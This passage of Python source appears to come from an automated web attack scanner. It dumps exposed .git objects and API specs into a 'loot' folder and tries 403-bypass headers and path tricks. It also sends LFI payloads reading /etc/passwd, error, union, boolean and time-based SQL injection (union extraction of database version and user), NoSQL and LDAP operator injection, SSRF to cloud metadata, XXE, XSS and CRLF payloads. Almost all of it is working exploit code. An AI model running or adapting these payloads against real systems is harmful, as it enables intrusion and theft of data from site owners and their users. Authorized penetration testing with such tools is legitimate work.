            except zlib.error:
                return None
            if len(raw) > limit:
                raw = raw[:limit]
            self.loot.raw(os.path.join(gdir, "objects", sha_[:2], sha_[2:]), r.content)
            return raw

        seen, files, commits = set(), 0, 0
        queue = [(sha, 0)]
        while queue and self.cfg.git_objects > 0 and not self.eng.budget.stopped:
            cur, depth = queue.pop(0)
            if cur in seen or depth > 4:
                continue
            seen.add(cur)
            self.cfg.git_objects -= 1
            raw = obj(cur)
            if not raw:
                continue
            hdr, _, payload = raw.partition(b"\x00")
            otype = hdr.split(b" ")[0]
            if otype == b"commit":
                commits += 1
                for line in payload.split(b"\n"):
                    if line.startswith(b"tree "):
                        queue.append((line[5:45].decode("ascii", "ignore"), depth + 1))
                        break
                if commits == 1:
                    self.rep.add("CRIT", "git-commit", jn(base, ".git/HEAD"),
                                 payload.decode("utf-8", "ignore")[:300], confidence="confirmed")
            elif otype == b"tree":
                i = 0
                while i < len(payload) - 20:
                    sp = payload.find(b" ", i)
                    if sp < 0:
                        break
                    nul = payload.find(b"\x00", sp)
                    if nul < 0 or nul + 21 > len(payload):
                        break
                    name = payload[sp + 1:nul].decode("utf-8", "ignore")
                    sub = payload[nul + 1:nul + 21].hex()
                    if name not in (".git",) and len(name) < 200:
                        self.new_paths.setdefault(base, set()).add(name)
                        files += 1
                    queue.append((sub, depth + 1))
                    i = nul + 21
            elif otype == b"blob":
                pass

        if files:
            self.rep.add("HIGH", "git-dump", jn(base, ".git/"),
                         f"objects: {len(seen)}, files in tree: {files}; "
                         f"recovered files in loot/{gdir}", f"git --git-dir=loot/{gdir} log",
                         confidence="confirmed")

    # ── 5. API ──
    def m_api(self, base):
        self.scan_list(base, API_PATHS, "api-doc", "MED")

    def m_graphql(self, base):
        q = '{"query":"query{__schema{types{name kind fields{name}}}}"}'
        for p in ("graphql", "api/graphql", "gql", "query", "v1/graphql"):
            u = jn(base, p)
            r, _ = self.eng.req("POST", u, body=q, headers={"Content-Type": "application/json"})
            if r is None or r.status_code != 200 or "__schema" not in btext(r):
                continue
            self.rep.add("HIGH", "graphql", u, 'Introspection is enabled', confidence="confirmed")
            self.loot.save(u, r.content, "application/json", "graphql")
            try:
                types = [t["name"] for t in json.loads(btext(r))["data"]["__schema"]["types"]][:200]
                for t in types:
                    if t.startswith("__"):
                        continue
                    self.new_paths.setdefault(base, set()).add("graphql?query={" + t + "{id}}")
            except Exception:
                pass
            break

    def m_openapi(self, base):
        for p in ("swagger.json", "openapi.json", "v3/api-docs", "api-docs", "swagger.yaml"):
            u = jn(base, p)
            r, _ = self.eng.req("GET", u)
            if r is None or r.status_code != 200:
                continue
            txt = btext(r)
            if '"paths"' not in txt and "swagger:" not in txt and "openapi:" not in txt:
                continue
            self.rep.add("HIGH", "openapi", u, 'API specification exposed', confidence="confirmed")
            self.loot.save(u, r.content, "application/json", "openapi")
            try:
                spec = json.loads(txt)
                for path, ops in list(spec.get("paths", {}).items())[:200]:
                    for meth in ops:
                        if meth.lower() in ("get", "post", "put", "delete", "patch"):
                            self.new_paths.setdefault(base, set()).add(
                                f"{meth.upper()} {path.lstrip('/')}")
            except Exception:
                pass
            break

    # ── 6. листинги и бэкапы ──
    def m_listing(self, base):
        marks = ("Index of /", "Directory listing for", "Parent Directory</a>",
                 "[To Parent Directory]", "<title>Directory listing")
        dirs = sorted({u for u in self.found.get(base, []) if urlparse(u).path.endswith("/")})
        for d in dirs[:250]:
            r, _ = self.eng.req("GET", d)
            if r is None or r.status_code != 200:
                continue
            if not any(m in btext(r) for m in marks):
                continue
            self.rep.add("HIGH", "dir-listing", d, 'Directory listing', confidence="confirmed")
            self.loot.save(d, r.content, r.headers.get("Content-Type", ""), "listing")
            for m in re.finditer(r'href="([^"?/][^"]{1,80})"', btext(r)):
                self.new_paths.setdefault(base, set()).add(
                    urlparse(d).path.lstrip("/") + m.group(1))

    def m_backup(self, base):
        c = []
        for u in list(dict.fromkeys(self.found.get(base, [])))[:200]:
            p = urlparse(u).path
            if not p or p.endswith("/"):
                continue
            c += [p + s for s in BACKUP_SUFFIX]
        self.scan_list(base, c, "backup", "HIGH")

    # ── 7. JS и sourcemap ──
    def m_js(self, base):
        r, _ = self.eng.req("GET", base)
        if r is None:
            return
        scripts = set()
        for m in re.finditer(r'<script[^>]+src=["\']([^"\']+)["\']', btext(r)):
            src = m.group(1)
            if src.startswith("//"):
                src = urlparse(base).scheme + ":" + src
            elif src.startswith("/"):
                src = jn(base, src)
            elif not src.startswith("http"):
                continue
            scripts.add(src)
        scripts = list(scripts)[:25]
        if not scripts:
            return
        self.rep.add("INFO", "js", base, f"scripts: {len(scripts)}", confidence="confirmed")
        for s in scripts:
            rr, _ = self.eng.req("GET", s)
            if rr is None or rr.status_code != 200:
                continue
            txt = btext(rr)
            found = set()
            for m in re.finditer(r'["\'](/(?:api|v\d|rest|graphql)/[\w\-/.]{2,60})["\']', txt):
                found.add(m.group(1).lstrip("/"))
            for m in re.finditer(r'["\'](/[\w\-]{3,30}\.(?:php|json|aspx|jsp))["\']', txt):
                found.add(m.group(1).lstrip("/"))
            if found:
                self.rep.add("LOW", "js-endpoints", s, f"+{len(found)}", confidence="confirmed")
                for f in list(found)[:60]:
                    self.new_paths.setdefault(base, set()).add(f)
            for name, rx in SECRET_RE[:11]:
                for m in rx.finditer(txt):
                    self.rep.add("MED", "js-secret-" + name, s, m.group(0)[:120],
                                 confidence="confirmed")
                    break
            if s.endswith(".js"):
                mm, _ = self.eng.req("GET", s + ".map")
                if mm is not None and mm.status_code == 200 and '"sources"' in btext(mm)[:2000]:
                    self.rep.add("MED", "sourcemap", s + ".map", 'source files exposed',
                                 confidence="confirmed")
                    self.loot.save(s + ".map", mm.content, "application/json", "sourcemap")

    # ── 8. методы ──
    def m_methods(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:150]:
            for m in ("OPTIONS", "TRACE", "PUT", "DELETE", "PATCH", "PROPFIND", "MKCOL"):
                if not self._seen(m, u):
                    continue
                r, _ = self.eng.req(m, u)
                if r is None:
                    continue
                if m == "OPTIONS" and r.headers.get("Allow"):
                    self.rep.add("MED", "methods-allow", u, r.headers["Allow"],
                                 confidence="confirmed")
                elif m == "TRACE" and "message/http" in r.headers.get("Content-Type", ""):
                    self.rep.add("LOW", "trace", u, 'TRACE is enabled', confidence="confirmed")
                elif m in ("PUT", "DELETE") and r.status_code in (200, 201, 204):
                    self.rep.add("LOW", "method-" + m, u, f"-> {r.status_code}",
                                 confidence="confirmed")
            for h in ("X-HTTP-Method-Override", "X-Method-Override"):
                for m in ("PUT", "DELETE"):
                    r, _ = self.eng.req("POST", u, headers={h: m})
                    if r is not None and r.status_code in (200, 201, 204):
                        self.rep.add("LOW", "method-override", u, f"{h}: {m}",
                                     confidence="confirmed")

    # ── 9. параметры ──
    def m_params(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:40]:
            if self.eng.budget.stopped:
                return
            r0, _ = self.eng.req("GET", u)
            if r0 is None or r0.status_code != 200:
                continue
            s0 = self._sig(r0)
            if not s0[1]:
                continue
            for p in PARAMS:
                r, _ = self.eng.req("GET", build_url(u, p, rnd(6)))
                if r is None or r.status_code != 200:
                    continue
                s = self._sig(r)
                if s[2] == s0[2]:
                    continue
                if abs(s[1] - s0[1]) > max(40, s0[1] * 0.05):
                    self.rep.add("LOW", "param", u, f"'{p}' changes the response", confidence="likely")
                    self.new_paths.setdefault(base, set()).add(
                        urlparse(u).path.lstrip("/") + f"?{p}=1")

    # ── 10. обход 403 ──
    HDR_BYPASS = [
        {"X-Forwarded-For": "127.0.0.1"}, {"X-Forwarded-For": "localhost"},
        {"X-Forwarded-For": "127.0.0.1, 127.0.0.1"}, {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"}, {"X-Remote-Addr": "127.0.0.1"},
        {"X-Client-IP": "127.0.0.1"}, {"X-Real-IP": "127.0.0.1"}, {"Client-IP": "127.0.0.1"},
        {"CF-Connecting-IP": "127.0.0.1"}, {"True-Client-IP": "127.0.0.1"},
        {"X-Custom-IP-Authorization": "127.0.0.1"}, {"Forwarded": "for=127.0.0.1;proto=https"},
        {"X-Forwarded-Host": "localhost"}, {"X-Host": "localhost"},
        {"X-Forwarded-Server": "localhost"}, {"Host": "localhost"},
        {"X-Forwarded-Port": "443"}, {"X-Forwarded-Proto": "https"},
        {"X-Forwarded-Prefix": "/"}, {"Accept": "application/json"},
        {"Accept-Encoding": "identity"}, {"Range": "bytes=0-65535"},
        {"X-Requested-With": "XMLHttpRequest"},
        {"Referer": "https://localhost/"}, {"Origin": "https://localhost"},
        {"X-Original-URL": "/"}, {"Content-Length": "0"},
    ]
    PATH_TRICKS = ["/", "/.", "//", "/..;/", ";", ";.json", "%20", "%09", "%00", "%2e",
                   "/%2e", "..;/", "?", "%3f", ".json", ".html", "~", "/index.php", "/?"]

    def _403_variants(self, url):
        p = urlparse(url)
        path = p.path
        root = urlunsplit((p.scheme, p.netloc, "", "", ""))
        out = []
        for h in self.HDR_BYPASS:
            out.append(("header " + json.dumps(h), url, h, "GET"))
        for hn in ("X-Original-URL", "X-Rewrite-URL"):
            out.append((f"header {hn}", root + "/", {hn: path}, "GET"))
        for m in ("POST", "HEAD", "OPTIONS", "PUT", "PATCH", "TRACE"):
            out.append((f"method {m}", url, {}, m))
        for t in self.PATH_TRICKS:
            out.append((f"path {t}", root + path + t, {}, "GET"))
        segs = path.strip("/").split("/")
        if re.search(r"[a-z]", path):
            out.append(("path case", root + path.swapcase(), {}, "GET"))
        if segs:
            alt = "/" + "/".join(s.upper() if i % 2 else s for i, s in enumerate(segs))
            out.append(("path case2", root + alt, {}, "GET"))
        out.append(("path dblenc", root + path.replace("/", "%2f"), {}, "GET"))
        out.append(("path enc-dot", root + path.replace(".", "%2e"), {}, "GET"))
        out.append(("path dbl-enc-dot", root + path.replace(".", "%252e"), {}, "GET"))
        name = segs[-1] if segs else ""
        if name.startswith("."):
            for t in ("%20", "/.", ";", "%00", "%2f", "..;/", "/", "%09"):
                out.append((f"dotfile {t}", root + path + t, {}, "GET"))
            out.append(("dotfile upper", root + path.upper(), {}, "GET"))
        if path.endswith("/"):
            for f in (".env", ".env.bak", "index.php", "index.html", ".gitignore",
                      "backup.zip", "db.sql", "config.php", ".htaccess"):
                out.append(("dir-file " + f, root + path + f, {}, "GET"))
        return out

    def m_403(self, base):
        targets = list(dict.fromkeys(self.found.get(base, [])))[:60]
        for p in (".env", ".git/config", "admin/", "backup/", "db/", "config/"):
            targets.append(jn(base, p))
        for url in dict.fromkeys(targets):
            r0, _ = self.eng.req("GET", url)
            if r0 is None or r0.status_code not in (401, 403):
                continue
            b_len = len(r0.content or b"")
            b_hash = hashlib.sha256(r0.content or b"").hexdigest()
            seen = {(r0.status_code, b_len, b_hash)}
            for label, vurl, hdrs, method in self._403_variants(url):
                if self.eng.budget.stopped:
                    return
                if not self._seen(method + "|" + label, vurl):
                    continue
                r, _ = self.eng.req(method, vurl, headers=hdrs)
                if r is None:
                    continue
                sig = (r.status_code, len(r.content or b""),
                       hashlib.sha256(r.content or b"").hexdigest())
                if sig in seen:
                    continue
                seen.add(sig)
                ln = len(r.content or b"")
                opened = r.status_code in (200, 201, 204, 206)
                changed = ln > max(64, b_len * 1.25) and r.status_code < 400
                if not (opened or changed):
                    continue
                curl = (f"curl -sk -X {method} '{vurl}'"
                        + "".join(f" -H '{k}: {v}'" for k, v in hdrs.items()))
                self.rep.add("CRIT" if opened else "MED", "bypass-403", vurl,
                             f"{label} -> {r.status_code} len={ln}", curl, "confirmed")
                self.found.setdefault(base, []).append(vurl)
                if opened:
                    ext = os.path.splitext(urlparse(vurl).path)[1].lower()
                    ct = r.headers.get("Content-Type", "")
                    if ext in DL_EXTS or ct.split(";")[0].strip().lower() in DL_CTYPES:
                        self.loot.save(vurl, r.content, ct, "bypass")
                break

    # ── 11. нулевой байт / обрезка / LFI ═─
    NB_EXT = [".jpg", ".png", ".gif", ".html", ".txt", ".zip", ".pdf", ".xml", ".bak"]
    LFI_PARAMS = """file filename page path include doc docid view template load read src
    url p f dir folder layout content lang theme module inc conf cfg action do op m section
    area skin tpl viewname cat news art""".split()
    LFI_READ = ["../../../../etc/passwd", "....//....//....//....//etc/passwd",
                "/etc/passwd", "..\\..\\..\\..\\windows\\win.ini",
                "php://filter/convert.base64-encode/resource=index",
                "php://filter/read=convert.base64-encode/resource=index.php",
                "file:///etc/passwd", "php://filter/resource=/etc/passwd"]
    LFI_MARKS = ("root:x:0:0", "[extensions]", "[fonts]", "PD9waHA", "W1xpbnRlcm5ldA")

    def _nb_is404(self, base, r):
        if r is None:
            return True
        sig = self._sig(r)
        return (sig[2] in self.soft_hash.get(base, set())
                or (r.status_code, len(r.content or b"") // 32) in self.soft.get(base, set()))

    def m_nullbyte(self, base):
        targets = [u for u in dict.fromkeys(self.found.get(base, []))
                   if urlparse(u).path not in ("", "/")][:45]
        for u in targets:
            if self.eng.budget.stopped:
                return
            p = urlparse(u)
            path, ext = p.path, os.path.splitext(p.path)[1].lower()
            root = urlunsplit((p.scheme, p.netloc, "", "", ""))
            base_r, _ = self.eng.req("GET", u)
            if base_r is None or base_r.status_code not in (200, 301, 302):
                continue
            b_sig = self._sig(base_r)

            variants = [("nul", path + "%00"), ("nul-bare", path + "%00" + rnd(3)),
                        ("trailing-dot", path + "."), ("trailing-space", path + "%20"),
                        ("semicolon", path + ";.jpg"), ("pathinfo", path + "/.jpg"),
                        ("ads", path + "::$DATA")]
            if ext:
                for e in self.NB_EXT:
                    variants.append(("nul" + e, path + "%00" + e))
                    variants.append(("dblenc" + e, path + "%2500" + e))
                variants.append(("dbl-ext", path + ext))
                variants.append(("upper", path.upper()))

            for label, vpath in dict.fromkeys(variants):
                if vpath == path:
                    continue
                vurl = root + vpath
                if not self._seen("NB|" + label, vurl):
                    continue
                r, _ = self.eng.req("GET", vurl)
                if r is None or r.status_code not in (200, 206):
                    continue
                if self._nb_is404(base, r):
                    continue
                sig = self._sig(r)
                curl = f"curl -sk '{vurl}'"
                if sig[2] == b_sig[2] and abs(sig[1] - b_sig[1]) < 96:
                    self.rep.add("LOW", "nb-ignored", vurl,
                                 f"{label}: NUL accepted; the same file was returned", curl, "confirmed")
                else:
                    self.rep.add("HIGH", "nb-bypass", vurl,
                                 f"{label}: {r.status_code} len={sig[1]} (baseline {b_sig[1]})",
                                 curl, "confirmed")
                    self.found.setdefault(base, []).append(vurl)
                    ct = r.headers.get("Content-Type", "")
                    if os.path.splitext(vpath.split("%00")[0])[1].lower() in DL_EXTS \
                            or ct.split(";")[0].strip().lower() in DL_CTYPES:
                        self.loot.save(vurl, r.content, ct, "nullbyte")
                    break

        self._nb_lfi(base)

    def _nb_lfi(self, base):
        pool = [u for u in dict.fromkeys(self.found.get(base, []))][:30]
        for u in pool:
            if self.eng.budget.stopped or self.lfi_budget <= 0:
                return
            have = [k for k, _ in parse_qsl(urlparse(u).query)]
            params = [p for p in have if p.lower() in self.LFI_PARAMS][:2] or have[:2]
            if not params:
                for guess in self.LFI_PARAMS:
                    r, _ = self.eng.req("GET", build_url(u, guess, "index"))
                    if r is not None and r.status_code == 200:
                        params = [guess]
                        break
            for param in params:
                self.lfi_budget -= 4
                r_a, _ = self.eng.req("GET", build_url(u, param, "index"))
                r_b, _ = self.eng.req("GET", build_url(u, param, "index.php"))
                r_c, _ = self.eng.req("GET", build_url(u, param, "dhz" + rnd(8)))
                if r_a is None or r_c is None:
                    continue
                if self._sig(r_a)[2] == self._sig(r_c)[2]:
                    continue
                glued = (r_b is not None and r_b.status_code == r_a.status_code
                         and self._sig(r_a)[2] == self._sig(r_b)[2])
                for pl in self.LFI_READ:
                    for suffix in ("", "\x00", "\x00.jpg", "\x00.php"):
                        if self.eng.budget.stopped or self.lfi_budget <= 0:
                            return
                        self.lfi_budget -= 1
                        val = pl + suffix
                        r, _ = self.eng.req("GET", build_url(u, param, val))
                        if r is None or r.status_code != 200:
                            continue
                        txt = btext(r)
                        if any(m in txt for m in self.LFI_MARKS) and \
                                self._sig(r)[2] != self._sig(r_a)[2]:
                            tag = "lfi-nullbyte" if suffix else ("lfi-glued" if glued else "lfi")
                            self.rep.add("CRIT", tag, build_url(u, param, val),
                                         f"'{param}'{'+NUL' if suffix else ''}",
                                         f"curl -sk '{build_url(u, param, val)}'", "confirmed")
                            self.new_paths.setdefault(base, set()).add(
                                urlparse(u).path.lstrip("/") + f"?{param}={val}")
                            return

    # ── 12. инъекции в БД ══
    INJ_PARAMS = """id pid uid gid cid nid aid bid sid tid rid did vid mid art cat catid category
    item itemid product proid news newsid article page pageno page_id user userid username login
    email file filename doc docid download order sort search q s keyword name type status date
    from to start end lang locale limit offset num no code key ref album brand model tag topic
    thread post comment month year tab view action op do section""".split()

    ERRB = ["'", '"', "')", '")', "\\", "';", "'\"", "%27", "1'", "1)", "`", "1`"]
    BOOLQ = [("' AND 1=1-- -", "' AND 1=2-- -"), ("' AND '1'='1", "' AND '1'='2"),
             (" AND 1=1-- -", " AND 1=2-- -"), (" AND 2>1-- -", " AND 1>2-- -"),
             ("' AND 1 LIKE 1-- -", "' AND 1 LIKE 2-- -"),
             ("' AND (1)=(1)-- -", "' AND (1)=(2)-- -")]
    TIMEB = [("' AND SLEEP(%d)-- -", 4), ("' AND (SELECT 1 FROM (SELECT SLEEP(%d))a)-- -", 4),
             ("';SELECT pg_sleep(%d)-- -", 4), ("' AND 1=(SELECT 1 FROM pg_sleep(%d))-- -", 4),
             ("';WAITFOR DELAY '0:0:%02d'-- -", 4),
             ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',%d)-- -", 4)]
    NOSQL_GET = ["[$ne]=1", "[$gt]=", "[$regex]=.*", "[$exists]=true", "[$where]=1",
                 "[$ne]=null", "[$in][]=1"]
    LDAPB = ["*", "*)(uid=*", ")(|(uid=*", "*))%00", "*)(cn=*"]

    def _send(self, method, url, param, val, timeout=None):
        if method == "POST":
            return self.eng.req("POST", url, body=urlencode({param: val}), timeout=timeout,
                                headers={"Content-Type": "application/x-www-form-urlencoded"})
        return self.eng.req("GET", build_url(url, param, val), timeout=timeout)

    def _inj_candidates(self, base):
        out, seen = [], set()
        urls = [u for u in dict.fromkeys(self.found.get(base, [])) if urlparse(u).path]
        for u in urls:
            p = urlparse(u)
            for k, v in parse_qsl(p.query, keep_blank_values=True):
                key = (u.split("?")[0], k)
                if key in seen:
                    continue
                seen.add(key)
                out.append((u, k, v))
            path = p.path.lower()
            dynamic = (re.search(r"\d{1,8}", path) or path.endswith(
                (".php", ".asp", ".aspx", ".jsp", ".do", ".action", ".cgi", ".json", ".py", ".rb")))
            if not dynamic or p.query:
                continue
            for k in self.INJ_PARAMS[:26]:
                key = (u, k)
                if key in seen:
                    continue
                seen.add(key)
                out.append((u, k, "1"))
        return out[:60]

    def m_dbinj(self, base):
        for url, param, orig in self._inj_candidates(base):
            if self.eng.budget.stopped or self.inj_budget <= 0:
                return
            self._db_one(base, url, param, orig)

    def _db_one(self, base, url, param, orig):
        prefix = orig if orig and len(orig) <= 24 else "1"
        method = "GET"
        b_r, _ = self.eng.req("GET", url)
        if b_r is None:
            return False
        b_txt, b_len = btext(b_r), len(b_r.content or b"")
        if b_r.status_code not in (200, 500, 401, 403):
            return False

        quote = ""
        for pl in self.ERRB:
            self.inj_budget -= 1
            r, _ = self._send(method, url, param, prefix + pl)
            if r is None:
                continue
            m = DB_ERROR_RE.search(btext(r))
            if m and m.group(0) not in b_txt:
                hit = build_url(url, param, prefix + pl)
                self.rep.add("CRIT", "sqli-error", hit, f"'{param}' → {m.group(0)}",
                             f"curl -sk '{hit}'", "confirmed")
                if self._db_union(base, url, param, prefix, pl if pl in ("'", '"') else "'",
                                  b_len):
                    return True
                break
            if pl in ("'", '"') and r.status_code == 500 and b_r.status_code != 500:
                quote = pl
                break

        if self._db_bool(url, param, prefix, b_txt, b_len):
            return True
        if self._db_time(url, param, prefix):
            return True
        if self._db_nosql(url, param, b_len):
            return True
        return False

    def _db_union(self, base, url, param, prefix, quote, b_len):
        cols = 0
        for n in range(1, 11):
            self.inj_budget -= 1
            r, _ = self._send("GET", url, param, f"{prefix}{quote} ORDER BY {n}-- -")
            if r is None:
                return False
            bad = (r.status_code >= 500 or DB_ERROR_RE.search(btext(r))
                   or len(r.content or b"") < b_len * 0.45)
            if bad:
                cols = n - 1
                break
        if not 1 <= cols <= 9:
            return False
        for kw in ("UNION SELECT", "UNION ALL SELECT"):
            nulls = ",".join(["NULL"] * cols)
            self.inj_budget -= 1
            r, _ = self._send("GET", url, param, f"{prefix}{quote} {kw} {nulls}-- -")
            if r is None or r.status_code != 200:
                continue
            for i in range(cols):
                marker = "dz" + rnd(5)
                cols_l = ["NULL"] * cols
                cols_l[i] = f"'{marker}'"
                self.inj_budget -= 1
                rm, _ = self._send("GET", url, param,
                                   f"{prefix}{quote} {kw} {','.join(cols_l)}-- -")
                if rm is None or marker not in btext(rm):
                    continue
                expr = "CONCAT_WS(0x7c,version(),database(),user())"
                cols_l[i] = expr
                self.inj_budget -= 1
                rx, _ = self._send("GET", url, param,
                                   f"{prefix}{quote} {kw} {','.join(cols_l)}-- -")
                dump = ""
                if rx is not None:
                    cands = re.findall(r"[\w.@$-]{2,60}\|[\w.@$-]{1,60}\|[\w.@$-]{1,60}",
                                       btext(rx))
                    dump = cands[0] if cands else ""
                payload = f"{prefix}{quote} {kw} {nulls}-- -"
                self.rep.add("CRIT", "sqli-union", build_url(url, param, payload),
                             f"columns={cols}, position {i+1}: {dump or 'marker reflected'}",
                             f"curl -sk '{build_url(url, param, payload)}'", "confirmed")
                return True
        return False

    def _db_bool(self, url, param, prefix, b_txt, b_len):
        if not b_len:
            return False
        for tpl_t, tpl_f in self.BOOLQ:
            if self.inj_budget <= 0:
                return False
            self.inj_budget -= 2
            r_t, _ = self._send("GET", url, param, prefix + tpl_t)
            r_f, _ = self._send("GET", url, param, prefix + tpl_f)
            if r_t is None or r_f is None:
                continue
            if r_t.status_code != 200 or r_f.status_code != 200:
                continue
            lt, lf = len(r_t.content or b""), len(r_f.content or b"")
            if self._sig(r_t)[2] == self._sig(r_f)[2]:
                continue
            d_t, d_f = abs(lt - b_len), abs(lf - b_len)
            if d_f <= d_t * 1.4 + 8 or d_f < 24:
                continue
            self.inj_budget -= 2
            r_t2, _ = self._send("GET", url, param, prefix + tpl_t)
            r_f2, _ = self._send("GET", url, param, prefix + tpl_f)
            if r_t2 is None or r_f2 is None:
                continue
            lt2, lf2 = len(r_t2.content or b""), len(r_f2.content or b"")
            if abs(lf2 - lf) > max(32, lf * 0.25) or abs(lt2 - lt) > max(32, lt * 0.25):
                continue
            self.rep.add("HIGH", "sqli-bool", build_url(url, param, prefix + tpl_t),
                         f"'{param}': true={lt} false={lf} (baseline {b_len})",
                         f"curl -sk '{build_url(url, param, prefix + tpl_f)}'", "confirmed")
            return True
        return False

    def _db_time(self, url, param, prefix):
        samples = []
        for _ in range(3):
            r, el = self.eng.req("GET", url)
            if r is None:
                return False
            samples.append(el)
        med = sorted(samples)[1]
        for tpl, delay in self.TIMEB:
            pl = tpl % delay
            hits = 0
            for _ in range(2):
                if self.inj_budget <= 0:
                    return False
                self.inj_budget -= 1
                r, el = self._send("GET", url, param, prefix + pl,
                                   timeout=max(self.cfg.timeout, delay + 9))
                if r is not None and el >= max(delay * 0.8, med + delay * 0.7):
                    hits += 1
            if hits == 2:
                hit = build_url(url, param, prefix + pl)
                self.rep.add("CRIT", "sqli-time", hit,
                             f"'{param}': consistent delay ~{delay}s (median {med:.2f}s)",
                             f"curl -sk '{hit}'", "confirmed")
                return True
        return False

    def _db_nosql(self, url, param, b_len):
        r0, _ = self.eng.req("GET", url)
        if r0 is None:
            return False
        base_sig = self._sig(r0)
        for suf in self.NOSQL_GET:
            if self.inj_budget <= 0:
                return False
            self.inj_budget -= 1
            u = build_url(url, param, "1") + "&" + quote(param) + suf
            r, _ = self.eng.req("GET", u, headers={"Accept": "application/json"})
            if r is None or r.status_code != 200:
                continue
            if self._sig(r)[2] == base_sig[2]:
                continue
            t = btext(r)
            err = any(s in t for s in ("MongoError", "MongoServerError", "BSONTypeError",
                                       "CastError", "PrismaClientKnownRequestError"))
            if err or abs(len(r.content or b"") - b_len) > max(120, b_len * 0.35):
                self.rep.add("HIGH", "nosql-operator", u, f"'{param}'{suf}",
                             f"curl -sk '{u}'", "likely")
                return True
        if not btext(r0).strip().startswith(("{", "[")):
            for pl in self.LDAPB:
                self.inj_budget -= 1
                r, _ = self._send("GET", url, param, pl)
                if r is None:
                    continue
                if any(s in btext(r) for s in ("LDAP", "javax.naming", "DirectoryServices")):
                    self.rep.add("MED", "ldap-inject", build_url(url, param, pl), f"'{param}'",
                                 confidence="likely")
                    return True
        return False

    # ── 13. инъекции шаблонов / файлов ──
    def m_ssti(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:25]:
            for p in [k for k, _ in parse_qsl(urlparse(u).query)][:2]:
                for pl, expect in SSTI:
                    r, _ = self.eng.req("GET", build_url(u, p, pl))
                    if r is not None and expect in btext(r):
                        self.rep.add("HIGH", "ssti", build_url(u, p, pl), f"'{p}' → {expect}",
                                     confidence="confirmed")
                        break

    def m_lfi(self, base):
        payloads = ["../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd",
                    "/etc/passwd", "php://filter/convert.base64-encode/resource=index.php",
                    "....//....//....//....//etc/passwd", "..\\..\\..\\..\\windows\\win.ini"]
        for u in list(dict.fromkeys(self.found.get(base, [])))[:25]:
            params = [k for k, _ in parse_qsl(urlparse(u).query)][:2]
            if not params:
                for guess in ("file", "page", "path", "include", "doc", "view", "template"):
                    r, _ = self.eng.req("GET", build_url(u, guess, "index"))
                    if r is not None and r.status_code == 200:
                        params.append(guess)
                        break
            for p in params:
                for pl in payloads:
                    r, _ = self.eng.req("GET", build_url(u, p, pl))
                    if r is None:
                        continue
                    txt = btext(r)
                    if "root:x:0:0" in txt or "[extensions]" in txt or "PD9waHA" in txt:
                        self.rep.add("HIGH", "lfi", build_url(u, p, pl), f"'{p}'",
                                     confidence="confirmed")
                        break

    def m_openredir(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:30]:
            for p in [k for k, _ in parse_qsl(urlparse(u).query)][:3]:
                for pl in REDIRECT_PAYLOADS:
                    r, _ = self.eng.req("GET", build_url(u, p, pl))
                    if r is None or r.status_code not in (301, 302, 303, 307, 308):
                        continue
                    loc = r.headers.get("Location", "")
                    if "example.org" in loc:
                        self.rep.add("MED", "open-redirect", build_url(u, p, pl), loc[:120],
                                     confidence="confirmed")
                        break

    def m_ssrf(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:25]:
            for p in [k for k, _ in parse_qsl(urlparse(u).query)][:2]:
                for pl in ("http://127.0.0.1:80", "http://169.254.169.254/latest/meta-data/",
                           "http://[::1]:80", "http://localhost:22"):
                    r, _ = self.eng.req("GET", build_url(u, p, pl))
                    if r is None:
                        continue
                    txt = btext(r)
                    if any(s in txt for s in ("ami-id", "root:x:0:0", "SSH-2.0", "localhost")):
                        self.rep.add("MED", "ssrf", build_url(u, p, pl), f"'{p}'",
                                     confidence="likely")
                        break

    def m_crlf(self, base):
        pl = "%0d%0aX-Injected:1"
        for u in list(dict.fromkeys(self.found.get(base, [])))[:20]:
            for p in [k for k, _ in parse_qsl(urlparse(u).query)][:2]:
                r, _ = self.eng.req("GET", build_url(u, p, pl))
                if r is not None and "x-injected" in {k.lower() for k in r.headers}:
                    self.rep.add("MED", "crlf", u, f"'{p}'", confidence="confirmed")

    def m_xss(self, base):
        pl = "dhz9x7\"><svg/onload=alert(1)>"
        for u in list(dict.fromkeys(self.found.get(base, [])))[:25]:
            for p in [k for k, _ in parse_qsl(urlparse(u).query)][:2]:
                r, _ = self.eng.req("GET", build_url(u, p, pl))
                if r is not None and "dhz9x7" in btext(r):
                    self.rep.add("LOW", "xss-reflect", u, f"'{p}' is reflected",
                                 confidence="likely")

    def m_xxe(self, base):
        body = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
                '<r>&x;</r>')
        for u in list(dict.fromkeys(self.found.get(base, [])))[:30]:
            r, _ = self.eng.req("POST", u, body=body,
                                headers={"Content-Type": "application/xml"})
            if r is not None and "root:x:0:0" in btext(r):
                self.rep.add("HIGH", "xxe", u, 'XML parser exposes files',
                             confidence="confirmed")

    # ── 14. платформенное ──
    def m_actuator(self, base):
        for p in ("actuator/env", "actuator/heapdump", "actuator/configprops",
                  "actuator/mappings", "actuator/httptrace", "actuator/loggers",
                  "actuator/gateway/routes", "env", "heapdump"):
            u = jn(base, p)
            r, _ = self.eng.req("GET", u)
            if r is None or r.status_code != 200:
                continue
            self.rep.add("HIGH", "actuator", u, f"len={len(r.content or b'')}",
                         confidence="confirmed")
            self.loot.save(u, r.content, r.headers.get("Content-Type", ""), "actuator")

    def m_debug(self, base):
        for p in ("_ignition/health-check", "_ignition/execute-solution", "_debugbar/open",
                  "_profiler/phpinfo", "telescope", "debug/default/view", "phpinfo.php",
                  "info.php", "server-status", "server-info", "console", "artisan"):
            self.check(base, jn(base, p), "debug", "MED")

    def m_wp(self, base):
        u = jn(base, "wp-json/wp/v2/users")
        r, _ = self.eng.req("GET", u)
        if r is not None and r.status_code == 200 and "[" in btext(r)[:3]:
            try:
                users = [x.get("slug") for x in json.loads(btext(r))][:30]
                self.rep.add("MED", "wp-users", u, ", ".join(filter(None, users)),
                             confidence="confirmed")
            except Exception:
                pass
        self.check(base, jn(base, "wp-config.php.bak"), "wp", "HIGH")
        self.check(base, jn(base, "xmlrpc.php"), "wp", "LOW")
